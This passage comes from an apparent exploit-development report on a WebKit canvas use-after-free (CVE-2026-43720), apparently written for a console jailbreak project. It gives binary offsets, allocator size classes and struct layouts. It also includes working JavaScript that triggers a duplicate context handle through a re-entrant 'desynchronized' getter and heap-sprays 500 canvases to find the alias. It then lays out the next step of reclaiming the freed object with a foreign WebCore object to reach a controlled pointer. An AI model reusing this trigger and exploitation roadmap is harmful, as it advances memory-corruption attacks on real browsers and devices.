  `JSCanvasPattern::toWrapped` before producing a pointer tag; otherwise it
  produces a string.
* `setFillStyle(StyleVariant&&)` maps Gradient→2/Pattern→3 and calls
  `setFillStyle(CanvasStyle)`; that function validates, realises saves, and
  copies the tagged 16-byte style into `State.fillStyle`.
* `fillStyle()` dispatches on the stored tag and copies the RefPtr with an
  increment; no unchecked downcast.
* `restore()` returns when `m_stateStack.size() < 2`; `realizeSavesLoop()` stops
  at `0x4000`.
* The `getContext` re-entrancy path: `m_context` check at entry, settings
  conversion (including the `desynchronized` property get) before
  `createContext2d`, then the overwrite and delete of the old context.
* `CanvasPattern`: refcount `+0`, `m_pattern` `+8`, `originClean` `+0x10`.
* `CanvasGradient`: refcount `+0`, `m_gradient` `+8`; `WeakPtr` `+0x10` from the
  source.

**INFERRED:**

* `CanvasRenderingContext::ref()/deref()` forward to `m_canvas` at `+0x20`
  (source is explicit; the binary only proves the field offset and the
  constructor, not the out-of-line forwarders).
* `m_cachedImageData` occupies `+0x268..+0x2b8` (from the zeroing/flag pattern;
  the field order matches the source).
* A foreign `0x2c1..0x300` WebCore object can reclaim the freed context and be
  consumed as a `CanvasRenderingContext2D` (mechanically follows from the
  untyped allocator; not demonstrated with a specific reclaim object).
* The stale-wrapper `deref()`/vtable/refcount primitives in §4 (they follow
  from the freed-context lifetime, but the exact reclaim timing is untested).
* The `"data"`/`"blob"` factories actually allocate the `0x2c8` object on a
  JS-reachable call (the strings and size are proven; the call timing is not).

**HYPOTHESIS:**

* A JS-reachable WebCore class in `0x2c1..0x300` exists that gives a
  controllable/known field at `+0x20` or a vtable slot useful for a controlled
  call. This is the next audit target, not a result.

---

## 7. Minimal oracle / closure

### 7.1 FillStyle/state-stack lane: closed

Named blocking checks:

1. `JSCanvasGradient::toWrapped` / `JSCanvasPattern::toWrapped` class checks at
   the JS boundary (`0x118db20`, `0x118f010`).
2. `StyleVariant` → `CanvasStyle` mapping (`0x1ff19e0`) and the full tagged
   16-byte copy in `setFillStyle(CanvasStyle)` (`0x1fe3600`).
3. Getter tag dispatch (`0x1ff1940`) with `bad_variant_access` on impossible
   tags.
4. `restore()` lower bound (`0x1fe29c9`, `size < 2 → return`) and
   `realizeSavesLoop` cap (`0x1fdec15`, `0x4000`).
5. One live C++ object behind both wrappers: no second object, no cross-object
   write.

**No further boot should be spent on "fillStyle type confusion".** The style
API is semantically sound in this build.

### 7.2 Minimal confirmatory probe (no hardware yet)

If the operator ever wants a cheap positive control that the reclaim is a
same-type alias and not a mistagged variant, this probe is sufficient and safe
(it only uses Canvas properties and real gradients/patterns):

```js
// cvA triggers CVE-2026-43720: inner != outer.
const cvA = document.createElement('canvas');
let inner = null, n = 0;
const opts = {};
Object.defineProperty(opts, 'desynchronized', {
  get() { if (++n === 1) inner = cvA.getContext('2d'); return false; },
  enumerable: true
});
const outer = cvA.getContext('2d', opts);
if (inner === outer) { report('PATCHED'); return; }

// Same-type reclaim with a unique sentinel per context.
const spray = [];
for (let i = 0; i < 500; i++) {
  const c = document.createElement('canvas');
  c.width = c.height = 1;
  const x = c.getContext('2d');
  // unique 'a' per context: 11.110011 + i*0.001
  x.setTransform(11.110011 + i * 0.001, 22.220022, 33.330033, 44.440044, 55.550055, 66.660066);
  spray.push({ c, x });
}
const m = inner.getTransform();
const k = spray.findIndex(s => Math.abs(s.x.getTransform().a - m.a) < 1e-9 &&
                               Math.abs(s.x.getTransform().b - 22.220022) < 1e-4);
if (k < 0) { report('NO-RECLAIM'); return; }
report('ALIAS spray[' + k + ']');        // one C++ object, two wrappers

// (a) back-pointer ownership: a benign alias reports the *spray* canvas.
report('CANVAS-IS-SPRAY=' + (inner.canvas === spray[k].c));

// (b) tag integrity: object-valued fillStyle must survive a round trip.
const g = inner.createLinearGradient(0, 0, 1, 1);
inner.fillStyle = g;
report('GRADIENT-ROUNDTRIP=' + (spray[k].x.fillStyle === g) +
       '|inner=' + (inner.fillStyle === g));   // true/true = benign

const src = document.createElement('canvas');
src.width = src.height = 1;
const p = inner.createPattern(src, 'repeat');
inner.strokeStyle = p;
report('PATTERN-ROUNDTRIP=' + (spray[k].x.strokeStyle === p)); // true = benign

// (c) a non-Canvas object must degrade to a string, never a pointer.
inner.fillStyle = { toString() { return 'rgb(1,2,3)'; } };
report('STRING-COERCION=' + inner.fillStyle);  // "#010203" (or rgb normalisation)

// (d) stack lower bound: extra restores are no-ops, never OOB.
for (let i = 0; i < 8; i++) inner.restore();
inner.globalAlpha = 0.5;
report('STACK-GUARD=' + (inner.globalAlpha === 0.5)); // true = guard held
```

Expected on a correct same-type alias: `ALIAS spray[k]`, `CANVAS-IS-SPRAY=true`,
`GRADIENT-ROUNDTRIP=true|inner=true`, `PATTERN-ROUNDTRIP=true`,
`STRING-COERCION` a colour string, `STACK-GUARD=true`. Any exception,
`bad variant access` abort, or object-identity mismatch in (b) would mean the
style lane is open — none is expected from the static audit.

### 7.3 The surviving probe (context slot, not fillStyle)

Do **not** conflate this with §7.2. To test the §5 finding, allocate a
JS-reachable WebCore object of size `0x2c1..0x300` *after* the trigger instead
of spraying contexts, then:

* call a minimal method on `inner` (e.g. `inner.getContextAttributes()`) and
  `inner.canvas`; a foreign reclaim should produce a wild pointer / abort, a
  same-type reclaim should not;
* trigger collection of `inner` (allocation churn, or `gc()` if exposed) and
  observe whether the finalizer's `m_canvas` deref (`+0x20`) faults, which is
  the controlled-pointer signal.

The immediate static prerequisite is to enumerate the 13 bucket sites above
(especially the `"data"`/`"blob"` `0x2c8` factories at `0x5e22d0`/`0x5e55c0`)
and confirm which is allocated on a JS call with a predictable lifetime. Until
that is done, no console time should be spent.

---

## 8. Bottom line for the project

* **CVE-2026-43720 gives a deterministic same-type duplicate handle.** That is
  real and confirmed publicly on 14.00, but it does not by itself give a
  pointer/type confusion through `fillStyle`/`strokeStyle`.
* **The style lane is closed** at the tag checks and the state-stack bounds;
  ordinary Canvas API behaviour cannot do better.
* **The CVE still matters** because (a) the context is owned by the element,
  not the wrapper, so a wrapper survives the context; (b) the context lives in
  an **untyped bmalloc size-class bucket** (`0x2c1..0x300`), so a foreign
  WebCore object can reclaim it. That is the lane to audit next. It is a
  context-slot vtable/`m_canvas` confusion, not a `CanvasStyle` confusion.
* The public "TZone blocks cross-type" phrasing should be corrected in our
  notes: it is a same-size-class + separate-JSC-heap effect, not a per-type
  allocator guarantee.

*End of report. Static only; no commit, no console.*
